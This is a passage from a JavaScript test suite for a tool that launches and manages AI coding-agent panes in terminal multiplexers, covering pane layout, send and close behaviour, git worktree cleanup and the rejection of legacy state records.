  expect(calls.split[0]).toMatchObject({ session: parentRef, pane: { cwd: root, name: "arena-a", agent: true, focus: false, split: "horizontal" } });
  await close("arena-a", {}, deps);
  expect(calls.close.at(-1).session).toBe(calls.split[0].ref);
  expect(readdirSync(panesDir()).filter((f) => f.startsWith("rex-layout-"))).toEqual([]);
});

test("later rex seats halve the largest live seat, down then right, and a closed seat leaves the layout", async () => {
  const parentRef = "rex:1:parent";
  const refs = ["rex:1:b1", "rex:1:b2", "rex:1:b3", "rex:1:b4"];
  let opened = 0;
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: parentRef },
    split: () => refs[opened++],
    alive: (ref) => !(ref === "rex:1:b3" && opened > 3),
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  for (const name of ["s1", "s2", "s3", "s4"]) await launch(options({ name, wait: false }), deps);
  expect(calls.split.map((c) => [c.session, c.pane.split])).toEqual([
    [parentRef, "horizontal"],
    ["rex:1:b1", "vertical"],
    ["rex:1:b1", "horizontal"],
    ["rex:1:b2", "horizontal"],
  ]);
  for (const name of ["s1", "s2", "s3", "s4"]) await close(name, {}, deps);
  expect(readdirSync(panesDir()).filter((f) => f.startsWith("rex-layout-"))).toEqual([]);
});

test("PSTACK_REX_PLACEMENT=tab gives a rex seat a window of its own via driver.open", async () => {
  const parentRef = "rex:1:parent";
  const { driver, calls } = makeDriver("rex", { adopt: { [rexSelf]: parentRef } });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv({ PSTACK_REX_PLACEMENT: "tab" }), clock: fakeClock() };
  await launch(options({ wait: false }), deps);
  expect(calls.open).toHaveLength(1);
  expect(calls.split).toHaveLength(0);
  await close("arena-a", {}, deps);
  expect(calls.close.at(-1).session).toBe(calls.open[0].ref);
});

test("a done record from the turn before a send is ignored until the harness reports again", async () => {
  const clock = fakeClock();
  const parentRef = "rex:1:parent";
  let polled = 0;
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: parentRef },
    status: () => {
      polled += 1;
      if (polled <= 3) return obs("done", { at: 5_000 });
      if (polled === 4) return obs("working", { at: clock.now() });
      write("result.md", "second\n");
      return obs("done", { at: clock.now() });
    },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock };
  await launch(options({ wait: false }), deps);
  clock.sleep(10_000);
  const out = await send("arena-a", { text: "-x continue" }, deps);
  expect(out).toMatchObject({ verdict: "done", result: "second\n" });
  expect(calls.send).toHaveLength(1);
  expect(calls.send[0].text).toBe(" -x continue");
});

test("in Rex a write agent's worktree comes from lane add and close hands it back", async () => {
  const dir = repo();
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "lane done\n"); return obs("done", { at: 4000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ access: "write", cwd: dir }), deps);
  const tree = `${dir}__worktrees/re-arena-a`;
  expect(out).toMatchObject({ verdict: "done", result: "lane done\n", worktree: tree, route: "lane" });
  expect(calls.open).toHaveLength(1);
  expect(calls.split).toHaveLength(0);
  expect(savedState().ids.pane).toBe(calls.open[0].ref);
  expect(savedState().worktree).toMatchObject({ path: tree, lane: "re-arena-a", opened: true });
  const laneJsonPath = join(gitIn(tree, "rev-parse", "--git-dir"), "lane.json");
  expect(JSON.parse(readFileSync(laneJsonPath, "utf8"))).toMatchObject({ handle: "re-arena-a", mux: "rex", session: calls.open[0].ref });
  expect((await close("arena-a", {}, deps)).worktree).toEqual({ path: tree, removed: true, branch: null });
  expect(calls.close.at(-1).session).toBe(calls.open[0].ref);
  expect(existsSync(tree)).toBe(false);
  expect(branches(dir)).toEqual(["main"]);
});

test("a lane write launch follows a custom worktree_dir in .lane.yaml and preserves subdirectory launch", async () => {
  const dir = repo();
  const elsewhere = join(realpathSync(root), "wt-elsewhere");
  mkdirSync(elsewhere);
  mkdirSync(join(dir, "pkg"));
  writeFileSync(join(dir, "pkg", "p.txt"), "p\n");
  writeFileSync(join(dir, ".lane.yaml"), `worktree_dir: ${elsewhere}\n`);
  gitIn(dir, "add", "pkg", ".lane.yaml");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "pkg");
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "r\n"); return obs("done", { at: 4000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const tree = join(elsewhere, "re-arena-a");
  const out = await launch(options({ access: "write", cwd: join(dir, "pkg") }), deps);
  expect(out).toMatchObject({ verdict: "done", worktree: tree, route: "lane" });
  expect(savedState().worktree.path).toBe(tree);
  expect(savedState().cwd).toBe(join(tree, "pkg"));
  expect(readFileSync(join(runDir(), "agent.sh"), "utf8")).toContain("cd 'pkg' && exec ");
  expect((await close("arena-a", {}, deps)).worktree).toEqual({ path: tree, removed: true, branch: null });
  expect(existsSync(tree)).toBe(false);
});

test("legacy state.json carrying worktree.workrex is rejected without deleting state or worktree", async () => {
  const dir = repo();
  const tree = `${dir}__worktrees/pstack-legacy-wx`;
  gitIn(dir, "worktree", "add", "-q", "-b", "pstack/legacy-wx", tree, "HEAD");
  const run = runDir("legacy-wx");
  mkdirSync(run, { recursive: true, mode: 0o700 });
  const stateFile = join(run, "state.json");
  const legacyState = {
    name: "legacy-wx",
    mux: "rex",
    harness: "codex",
    model: "gpt-6.1-sol",
    effort: "xhigh",
    access: "write",
    run,
    cwd: tree,
    worktree: { repo: dir, path: tree, branch: "pstack/legacy-wx", base: gitIn(dir, "rev-parse", "HEAD"), workrex: "pstack-legacy-wx", opened: true },
    parent: { mux: "rex", pane: "rex:1:parent" },
    ids: { pane: "rex:1:legacy-child", shell: true },
    startedAt: new Date().toISOString(),
  };
  writeFileSync(stateFile, JSON.stringify(legacyState));
  writeFileSync(join(run, "question.md"), "Still here?\n");
  const { driver } = makeDriver("rex");
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };

  for (const call of [
    () => waitFor("legacy-wx", {}, deps),
    () => send("legacy-wx", { text: "hi" }, deps),
    () => peek("legacy-wx", deps),
    () => close("legacy-wx", {}, deps),
    () => askParent(run, deps),
  ]) {
    await expect(call()).rejects.toThrow(
      `Pane agent legacy-wx uses a legacy Workrex state record (pstack-legacy-wx in ${dir}). Run \`cd ${dir} && lane remove pstack-legacy-wx\``,
    );
  }
  expect(existsSync(stateFile)).toBe(true);
  expect(existsSync(run)).toBe(true);
  expect(existsSync(tree)).toBe(true);
  expect((await list(deps)).map((a) => a.name)).toContain("legacy-wx");
});

test("a done verdict names the close command, a later launch lists finished agents, and close --finished closes only those", async () => {
  const parentRef = "rex:1:parent";
  const refs = ["rex:1:f1", "rex:1:f2", "rex:1:f3"];
  let opened = 0;
  let currentParent = parentRef;
  const results = new Set(["f1", "f2"]);
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: parentRef },
    split: () => refs[opened++],
    isCurrent: (ref) => ref === currentParent,
    status: (ref) => {
      const name = `f${refs.indexOf(ref) + 1}`;
      if (results.has(name)) write("result.md", "ok\n", name);
      return obs(results.has(name) ? "done" : "working", { at: 1e9 });
    },
  });
  const deps = (env = rexEnv()) => ({ driverFor: driverMap({ rex: driver }), env, clock: fakeClock() });
  const first = await launch(options({ name: "f1" }), deps());
  expect(first.next).toEndWith("close --name f1");
  expect(first.finished).toBeUndefined();
  expect((await launch(options({ name: "f2" }), deps())).finished).toEqual(["f1"]);
  const third = await launch(options({ name: "f3", wait: false }), deps());
  expect(third.finished).toEqual(["f1", "f2"]);
  expect(third.finishedHint).toEndWith("close --finished");
  expect((await list(deps())).filter((a) => a.finished).map((a) => a.name).sort()).toEqual(["f1", "f2"]);
  currentParent = "rex:1:other";
  expect((await list(deps())).some((a) => a.finished)).toBe(false);
  currentParent = parentRef;
  expect((await closeFinished(deps())).closed.map((c) => c.name)).toEqual(["f1", "f2"]);
  expect((await list(deps())).map((a) => a.name)).toEqual(["f3"]);
  expect(calls.close.map((c) => c.session)).toEqual(["rex:1:f1", "rex:1:f2"]);
  await close("f3", {}, deps());
});

test("selfState resolves the caller's live agent through driver.isCurrent and driver.alive", async () => {
  let currentRef = null;
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    isCurrent: (ref) => ref === currentRef,
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  await launch(options({ name: "minimal", wait: false }), deps);
  currentRef = savedState("minimal").ids.pane;
  expect((await selfState(deps))?.name).toBe("minimal");
  await close("minimal", {}, deps);
  expect(await selfState(deps)).toBeNull();
});

test("CLI entrypoint runs asynchronously under node and prints JSON", () => {
  const r = spawnSync("node", [script, "list"], {
    encoding: "utf8",
    env: { ...process.env, PSTACK_PANES_DIR: panesDir() },
  });
  expect(r.status).toBe(0);
  expect(JSON.parse(r.stdout)).toEqual([]);
});

test("close retains the run directory when driver.close/alive or legacy adopt fails with a transport error", async () => {
  const { driver } = makeDriver("herdr", {
    status: () => { write("result.md", "ok\n"); return obs("done", { at: 1000 }); },
    close: () => { throw new Error("connection refused"); },
    alive: () => { throw new Error("connection refused"); },
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  const res = await close("arena-a", {}, deps);
  expect(res).toMatchObject({ closed: false, kept: runDir() });
  expect(existsSync(runDir())).toBe(true);
  expect(existsSync(join(runDir(), "result.md"))).toBe(true);

  const legacyDir = runDir("legacy-a");
  mkdirSync(legacyDir, { recursive: true, mode: 0o700 });
  writeFileSync(join(legacyDir, "state.json"), JSON.stringify({
    name: "legacy-a", mux: "herdr", harness: "codex", model: "m", effort: null, access: "read",
    run: legacyDir, cwd: root, worktree: null, parent: null,
    ids: { server: "wP", tab: "wP:t9", pane: "wP:p9" }, startedAt: new Date().toISOString(),
  }));
  const { driver: unreachable } = makeDriver("herdr", {
    adopt: () => { throw new Error("connection refused"); },
  });
  const legacyRes = await close("legacy-a", {}, { driverFor: driverMap({ herdr: unreachable }), env: herdrEnv(), clock: fakeClock() });
  expect(legacyRes).toMatchObject({ closed: false, kept: legacyDir });
  expect(existsSync(legacyDir)).toBe(true);
});

test("send --text refuses to type into a blocked pane, preserves question.md, and does not mark answered", async () => {
  let isBlocked = false;
  let sentCount = 0;
  const { driver, calls } = makeDriver("herdr", {
    send: () => { sentCount += 1; },
    status: () => {
      if (sentCount > 0) {
        write("result.md", "answered\n");
        return obs("done", { at: 5000 });
      }
      if (!existsSync(join(runDir(), "question.md"))) {
        write("question.md", "Which branch?\n");
        return obs("done", { at: 1000 });
      }
      if (isBlocked) return obs("blocked", { at: 2000 });
      return obs("done", { at: 1000 });
    },
    capture: "Allow Bash? [y/n]\n",
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  const asked = await launch(options(), deps);
  expect(asked.verdict).toBe("question");

  isBlocked = true;
  const blocked = await send("arena-a", { text: "main", answer: asked.questionId }, deps);
  expect(blocked).toMatchObject({ verdict: "blocked", screen: "Allow Bash? [y/n]", questionId: asked.questionId });
  expect(calls.send).toHaveLength(0);
  expect(existsSync(join(runDir(), "question.md"))).toBe(true);
  expect(existsSync(join(runDir(), "question.md.prev"))).toBe(false);
  expect(savedState().answered).toBeUndefined();

  isBlocked = false;
  const delivered = await send("arena-a", { text: "main", answer: asked.questionId }, deps);
  expect(delivered).toMatchObject({ verdict: "done", result: "answered\n" });
  expect(calls.send).toHaveLength(1);
});

test("hookless tuios keeps waiting past 90s for result.md and returns timeout (never stalled/idle) at deadline", async () => {
  const clock = fakeClock();
  const { driver } = makeDriver("tuios", {
    status: () => {
      if (clock.now() >= 120_000) write("result.md", "late hookless result\n");
      return obs("unknown", { changedAt: null, activeAt: null });
    },
    capture: "static hookless screen\n",
  });
  const deps = { driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock };
  const doneOut = await launch(options({ timeoutMs: 200_000 }), deps);
  expect(doneOut).toMatchObject({ verdict: "done", result: "late hookless result\n" });
  expect(clock.now()).toBeGreaterThanOrEqual(120_000);

  await close("arena-a", {}, deps);
  const timeoutClock = fakeClock();
  const { driver: neverDone } = makeDriver("tuios", {
    status: obs("unknown", { changedAt: null, activeAt: null }),
    capture: "still working\n",
  });
  const timeoutOut = await launch(options({ timeoutMs: 120_000 }), { driverFor: driverMap({ tuios: neverDone }), env: tuiosEnv(), clock: timeoutClock });
  expect(timeoutOut).toMatchObject({ verdict: "timeout", screen: "still working" });
  expect(timeoutClock.now()).toBeGreaterThanOrEqual(120_000);
});

test("legacy tmux worker on another server does not claim caller in selfState", async () => {
  mkdirSync(runDir("other-srv"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("other-srv"), "state.json"), JSON.stringify({
    name: "other-srv", mux: "tmux", run: runDir("other-srv"),
    ids: { pane: "%2", window: "@2", server: "/tmp/tmux-501/sockA,1,0" },
  }));
  const { driver } = makeDriver("tmux", {
    adopt: { "%2": "tmux:window:@2:%2:2" },
    isCurrent: (ref) => ref === "tmux:window:@2:%2:2",
  });
  const depsFor = (TMUX) => ({ driverFor: driverMap({ tmux: driver }), env: tmuxEnv({ TMUX, TMUX_PANE: "%2" }), clock: fakeClock() });
  expect(await selfState(depsFor("/tmp/tmux-501/sockB,2,0"))).toBeNull();
  expect(await selfState(depsFor("/tmp/tmux-501/sockA,999,0"))).toBeNull();
  expect((await selfState(depsFor("/tmp/tmux-501/sockA,1,0")))?.name).toBe("other-srv");
});

test("selfState disambiguates a Rex split child inside a tab-placed parent while still rejecting unrelated duplicates", async () => {
  const tabRef = "rex:1:parent-tab";
  const childRef = "rex:1:child-split";
  mkdirSync(runDir("worker"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("worker"), "state.json"), JSON.stringify({
    name: "worker", mux: "rex", run: runDir("worker"), ids: { pane: tabRef },
  }));
  mkdirSync(runDir("worker-fix"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("worker-fix"), "state.json"), JSON.stringify({
    name: "worker-fix", mux: "rex", run: runDir("worker-fix"),
    parent: { mux: "rex", pane: tabRef }, ids: { pane: childRef, split: true },
  }));
  const { driver } = makeDriver("rex", {
    alive: (ref) => ref === tabRef || ref === childRef,
    isCurrent: (ref) => ref === tabRef || ref === childRef,
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  expect((await selfState(deps))?.name).toBe("worker-fix");

  mkdirSync(runDir("stranger"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("stranger"), "state.json"), JSON.stringify({
    name: "stranger", mux: "rex", run: runDir("stranger"), ids: { pane: "rex:1:stranger" },
  }));
  const { driver: dupDriver } = makeDriver("rex", {
    alive: () => true,
    isCurrent: () => true,
  });
  await expect(selfState({ driverFor: driverMap({ rex: dupDriver }), env: rexEnv(), clock: fakeClock() }))
    .rejects.toThrow("More than one live pane agent claims this pane");
});

test("send --keys normalizes lowercase c-c and c-d to C-c and C-d", async () => {
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: [obs("idle", { at: 0 }), () => { write("result.md", "ok\n"); return obs("done", { at: 1000 }); }],
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  await launch(options({ wait: false }), deps);
  await send("arena-a", { keys: "c-c c-d esc" }, deps);
  expect(calls.keys[0].keys).toEqual(["C-c", "C-d", "Escape"]);
});

test("finishedOpen and closeFinished ignore legacy tmux workers from another server via ids.server", async () => {
  mkdirSync(runDir("foreign-fin"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("foreign-fin"), "state.json"), JSON.stringify({
    name: "foreign-fin", mux: "tmux", run: runDir("foreign-fin"),
    delivered: new Date().toISOString(),
    parent: { mux: "tmux", pane: "%0" },
    ids: { pane: "%5", window: "@5", server: "/tmp/tmux-501/sockA,1,0" },
  }));
  const { driver, calls } = makeDriver("tmux", {
    adopt: { "%0": "tmux:window:@0:%0:2", "@5": "tmux:window:@5:%5:2" },
    isCurrent: (ref) => ref === "tmux:window:@0:%0:2",
  });
  const foreignDeps = { driverFor: driverMap({ tmux: driver }), env: tmuxEnv({ TMUX: "/tmp/tmux-501/sockB,2,0" }), clock: fakeClock() };
  expect((await list(foreignDeps)).some((a) => a.finished)).toBe(false);
  expect((await closeFinished(foreignDeps)).closed).toEqual([]);
  expect(calls.close).toEqual([]);

  const sameDeps = { driverFor: driverMap({ tmux: driver }), env: tmuxEnv({ TMUX: "/tmp/tmux-501/sockA,1,0" }), clock: fakeClock() };
  expect((await list(sameDeps)).find((a) => a.name === "foreign-fin")?.finished).toBe(true);
});

test("send --text on a blocked pane with a prior result.md returns blocked (not stale done) and uses one pre-send status read", async () => {
  let blocked = false;
  let statusCallsDuringSend = 0;
  let tracking = false;
  const { driver, calls } = makeDriver("herdr", {
    status: () => {
      if (tracking) statusCallsDuringSend += 1;
      if (blocked) return obs("blocked", { at: 2000 });
      write("result.md", "old turn output\n");
      return obs("done", { at: 1000 });
    },
    capture: "Confirm dialog? [y/n]\n",
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  expect(await launch(options(), deps)).toMatchObject({ verdict: "done", result: "old turn output\n" });

  blocked = true;
  tracking = true;
  const out = await send("arena-a", { text: "follow up" }, deps);
  expect(out).toMatchObject({ verdict: "blocked", screen: "Confirm dialog? [y/n]" });
  expect(out.result).toBeUndefined();
  expect(statusCallsDuringSend).toBe(1);
  expect(calls.send).toHaveLength(0);
  expect(readFileSync(join(runDir(), "result.md"), "utf8")).toBe("old turn output\n");
  expect(existsSync(join(runDir(), "result.md.prev"))).toBe(false);
});

test("an answer delivered before the pane blocks during settle is marked answered so retry returns stale", async () => {
  const { driver, calls } = makeDriver("herdr", {
    status: [
      () => { write("question.md", "Which branch?\n"); return obs("done", { at: 1000 }); },
      obs("done", { at: 1000 }),
      obs("blocked", { at: 2000 }),
    ],
    capture: "Allow Bash after answer? [y/n]\n",
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  const asked = await launch(options(), deps);
  expect(asked.verdict).toBe("question");

  const first = await send("arena-a", { text: "main", answer: asked.questionId }, deps);
  expect(first).toMatchObject({ verdict: "blocked", screen: "Allow Bash after answer? [y/n]" });
  expect(calls.send).toHaveLength(1);
  expect(savedState().answered).toBe(asked.questionId);

  const retry = await send("arena-a", { text: "main", answer: asked.questionId }, deps);
  expect(retry).toEqual({ name: "arena-a", verdict: "stale", detail: `question ${asked.questionId} was already answered` });
  expect(calls.send).toHaveLength(1);
});

test("legacy tmux server matching handles comma-containing socket paths", async () => {
  mkdirSync(runDir("comma-srv"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("comma-srv"), "state.json"), JSON.stringify({
    name: "comma-srv", mux: "tmux", run: runDir("comma-srv"),
    ids: { pane: "%2", window: "@2", server: "/tmp/dev,sockets,A,11,0" },
  }));
  const { driver } = makeDriver("tmux", {
    adopt: { "%2": "tmux:window:@2:%2:11" },
    isCurrent: (ref) => ref === "tmux:window:@2:%2:11",
  });
  const depsFor = (TMUX) => ({ driverFor: driverMap({ tmux: driver }), env: tmuxEnv({ TMUX, TMUX_PANE: "%2" }), clock: fakeClock() });
  expect(await selfState(depsFor("/tmp/dev,sockets,B,10,0"))).toBeNull();
  expect(await selfState(depsFor("/tmp/dev,sockets,A,99,0"))).toBeNull();
  expect((await selfState(depsFor("/tmp/dev,sockets,A,11,2")))?.name).toBe("comma-srv");
});

test("selfState rejects duplicate split siblings and cross-mux prefix collisions", async () => {
  mkdirSync(runDir("seat"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("seat"), "state.json"), JSON.stringify({
    name: "seat", mux: "rex", run: runDir("seat"), ids: { pane: "rex:1:same", split: true },
  }));
  mkdirSync(runDir("seat-fix"), { recursive: true, mode: 0o700 });
  writeFileSync(join(runDir("seat-fix"), "state.json"), JSON.stringify({
    name: "seat-fix", mux: "rex", run: runDir("seat-fix"), ids: { pane: "rex:1:same", split: true },
  }));
  const { driver: rex } = makeDriver("rex", { alive: () => true, isCurrent: () => true });
  await expect(selfState({ driverFor: driverMap({ rex }), env: rexEnv(), clock: fakeClock() }))
    .rejects.toThrow("More than one live pane agent claims this pane (seat, seat-fix)");

  writeFileSync(join(runDir("seat"), "state.json"), JSON.stringify({
    name: "seat", mux: "tmux", run: runDir("seat"), ids: { pane: "tmux:pane:%1:%1:1" },
  }));
  const { driver: tmux } = makeDriver("tmux", { alive: () => true, isCurrent: () => true });
  await expect(selfState({ driverFor: driverMap({ rex, tmux }), env: { ...rexEnv(), ...tmuxEnv() }, clock: fakeClock() }))
    .rejects.toThrow("More than one live pane agent claims this pane (seat, seat-fix)");
});

test("write launch via lane succeeds when process stdin is piped with text", () => {
  const dir = repo();
  const runnerScript = join(root, "piped-launch.mjs");
  const paneAgentUrl = new URL("../plugins/pstack/skills/poteto-mode/scripts/pane-agent.mjs", import.meta.url).href;
  writeFileSync(runnerScript, `
    import { launch, close } from ${JSON.stringify(paneAgentUrl)};
    const live = new Set();
    const driver = {
      id: "rex",
      async available() { return true; },
      async find() { return null; },
      async epoch() { return "test-epoch"; },
      reportsState() { return true; },
      async isCurrent() { return false; },
      async open() { const ref = "rex:ref:piped-1"; live.add(ref); return ref; },
      async alive(ref) { return live.has(ref); },
      async close(ref) { live.delete(ref); },
    };
    const deps = {
      driverFor: async () => driver,
      env: {
        HOME: ${JSON.stringify(join(root, "home"))},
        XDG_CONFIG_HOME: ${JSON.stringify(join(root, "xdg-config"))},
        XDG_STATE_HOME: ${JSON.stringify(join(root, "xdg-state"))},
        PSTACK_PANES_DIR: ${JSON.stringify(panesDir())},
        REX_SESSION: "session:s1",
        REX_BLOCK: ${JSON.stringify(rexSelf)},
        REX_SERVER: "unix:///rex.sock",
        PATH: process.env.PATH,
      },
      clock: { now: () => 0, sleep: async () => {} },
    };
    const out = await launch({
      name: "piped-a", harness: "codex", model: "gpt-6.1-sol", effort: "xhigh",
      access: "write", brief: ${JSON.stringify(brief)}, cwd: ${JSON.stringify(dir)}, wait: false,
    }, deps);
    const closed = await close("piped-a", {}, deps);
    console.log(JSON.stringify({ out, closed }));
  `);
  const res = spawnSync("node", [runnerScript], {
    input: "some piped text\n",
    encoding: "utf8",
    timeout: 15_000,
  });
  expect(res.stderr).not.toContain("Cannot use --agent when stdin is piped");
  expect({ code: res.status, stderr: res.stderr }).toEqual({ code: 0, stderr: "" });
  const parsed = JSON.parse(res.stdout);
  expect(parsed.out).toMatchObject({ name: "piped-a", launched: true });
  expect(parsed.closed).toMatchObject({ closed: true, worktree: { removed: true, branch: null } });
});

test("ordinary close preserves an existing branch the worker switched to while removing pstack/<name> and worktree", async () => {
  const dir = repo();
  gitIn(dir, "branch", "keepme");
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ access: "write", cwd: dir }), deps);
  const tree = out.worktree;
  gitIn(tree, "checkout", "-q", "keepme");

  const closed = await close("arena-a", {}, deps);
  expect(closed).toMatchObject({ closed: true, kept: null, worktree: { path: tree, removed: true, branch: null } });
  expect(existsSync(tree)).toBe(false);
  expect(branches(dir)).toEqual(["keepme", "main"]);
});

test("ordinary close closes the pane before checking cleanliness so edits flushed on shutdown are preserved", async () => {
  const dir = repo();
  let tree = null;
  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n"); return obs("done", { at: 1000 }); },
    close: () => {
      if (tree && existsSync(tree)) writeFileSync(join(tree, "flushed.txt"), "saved on exit\n");
    },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ access: "write", cwd: dir }), deps);
  tree = out.worktree;

  const closed = await close("arena-a", {}, deps);
  expect(closed).toMatchObject({ closed: true, kept: null, worktree: { path: tree, removed: false, branch: "pstack/arena-a" } });
  expect(existsSync(join(tree, "flushed.txt"))).toBe(true);
  expect(readFileSync(join(tree, "flushed.txt"), "utf8")).toBe("saved on exit\n");
});

test("ordinary close still closes the pane via driver when worktree dir was already deleted, and retains state if driver.close fails", async () => {
  const dir = repo();
  let closeThrows = false;
  let aliveVal = true;
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n"); return obs("done", { at: 1000 }); },
    alive: () => aliveVal,
    close: () => {
      if (closeThrows) throw new Error("rex unreachable");
      aliveVal = false;
    },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ access: "write", cwd: dir }), deps);
  const tree = out.worktree;
  gitIn(dir, "worktree", "remove", "--force", tree);
  expect(existsSync(tree)).toBe(false);

  closeThrows = true;
  const failed = await close("arena-a", {}, deps);
  expect(failed).toMatchObject({ closed: false, kept: runDir(), worktree: { path: tree, removed: true } });
  expect(existsSync(runDir())).toBe(true);

  closeThrows = false;
  const closed = await close("arena-a", {}, deps);
  expect(closed).toMatchObject({ closed: true, kept: null, worktree: { path: tree, removed: true, branch: null } });
  expect(calls.close.length).toBeGreaterThanOrEqual(2);
  expect(aliveVal).toBe(false);
  expect(existsSync(runDir())).toBe(false);
  expect(branches(dir)).toEqual(["main"]);
});

test("ordinary close removes an unused worktree launched from an unmerged feature branch", async () => {
  const dir = repo();
  gitIn(dir, "checkout", "-q", "-b", "feature/wip");
  writeFileSync(join(dir, "feat.txt"), "wip\n");
  gitIn(dir, "add", "feat.txt");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "wip");

  const { driver } = makeDriver("rex", {
    adopt: { [rexSelf]: "rex:1:parent" },
    status: () => { write("result.md", "done\n"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options({ access: "write", cwd: dir }), deps);
  const tree = out.worktree;

  const closed = await close("arena-a", {}, deps);
  expect(closed).toMatchObject({ closed: true, kept: null, worktree: { path: tree, removed: true, branch: null } });
  expect(existsSync(tree)).toBe(false);
  expect(branches(dir)).toEqual(["feature/wip", "main"]);
});

test("close and close --discard surface pre_remove hook failures, retain state.run, and succeed on retry after fixing the hook", async () => {
  const dir = repo();
  for (const discard of [false, true]) {
    const name = discard ? "hook-discard" : "hook-plain";
    const flagFile = join(root, `allow-remove-${name}`);
    writeFileSync(join(dir, ".lane.yaml"), `pre_remove:\n  - "test -f '${flagFile}' || exit 7"\n`);
    gitIn(dir, "add", ".lane.yaml");
    gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", `hook-${name}`);

    const { driver } = makeDriver("rex", {
      adopt: { [rexSelf]: "rex:1:parent" },
      status: () => { write("result.md", "done\n", name); return obs("done", { at: 1000 }); },
    });
    const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
    const out = await launch(options({ name, access: "write", cwd: dir }), deps);
    const tree = out.worktree;
    if (discard) writeFileSync(join(tree, "dirty.txt"), "dirty\n");

    const first = await close(name, { discard }, deps);
    expect(first).toMatchObject({ closed: true, kept: runDir(name), worktree: { path: tree, removed: false } });
    expect(first.error).toMatch(/pre_remove|exit|7/i);
    expect(existsSync(runDir(name))).toBe(true);
    expect(existsSync(tree)).toBe(true);

    writeFileSync(flagFile, "ok\n");
    const retry = await close(name, { discard }, deps);
    expect(retry).toMatchObject({ closed: true, kept: null, worktree: { path: tree, removed: true, branch: null } });
    expect(retry.error).toBeUndefined();
    expect(existsSync(runDir(name))).toBe(false);
    expect(existsSync(tree)).toBe(false);
  }
});

test("legacy plain-git worktree state.json is rejected on all operations without deleting state or worktree", async () => {
  const dir = repo();
  const tree = `${dir}__worktrees/pstack-legacy-git`;
  gitIn(dir, "worktree", "add", "-q", "-b", "pstack/legacy-git", tree, "HEAD");
  const run = runDir("legacy-git");
  mkdirSync(run, { recursive: true, mode: 0o700 });
  const stateFile = join(run, "state.json");
  writeFileSync(stateFile, JSON.stringify({
    name: "legacy-git",
    mux: "rex",
    harness: "codex",
    model: "gpt-6.1-sol",
    effort: "xhigh",
    access: "write",
    run,
    cwd: tree,
    worktree: { repo: dir, path: tree, branch: "pstack/legacy-git", base: gitIn(dir, "rev-parse", "HEAD"), cwd: tree },
    parent: { mux: "rex", pane: "rex:1:parent" },
    ids: { pane: "rex:1:legacy-git-pane" },
    startedAt: new Date().toISOString(),
  }));
  const { driver } = makeDriver("rex");
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };

  for (const call of [
    () => close("legacy-git", {}, deps),
    () => close("legacy-git", { discard: true }, deps),
    () => waitFor("legacy-git", {}, deps),
    () => send("legacy-git", { text: "hi" }, deps),
    () => peek("legacy-git", deps),
  ]) {
    await expect(call()).rejects.toThrow(/legacy plain-git worktree.*git -C .* worktree remove/);
  }
  expect(existsSync(stateFile)).toBe(true);
  expect(existsSync(tree)).toBe(true);
});

test("selfState rejects live legacy workrex and plain-git worktree records before nested launch opens a child pane", async () => {
  const dir = repo();
  for (const [name, worktree, pattern] of [
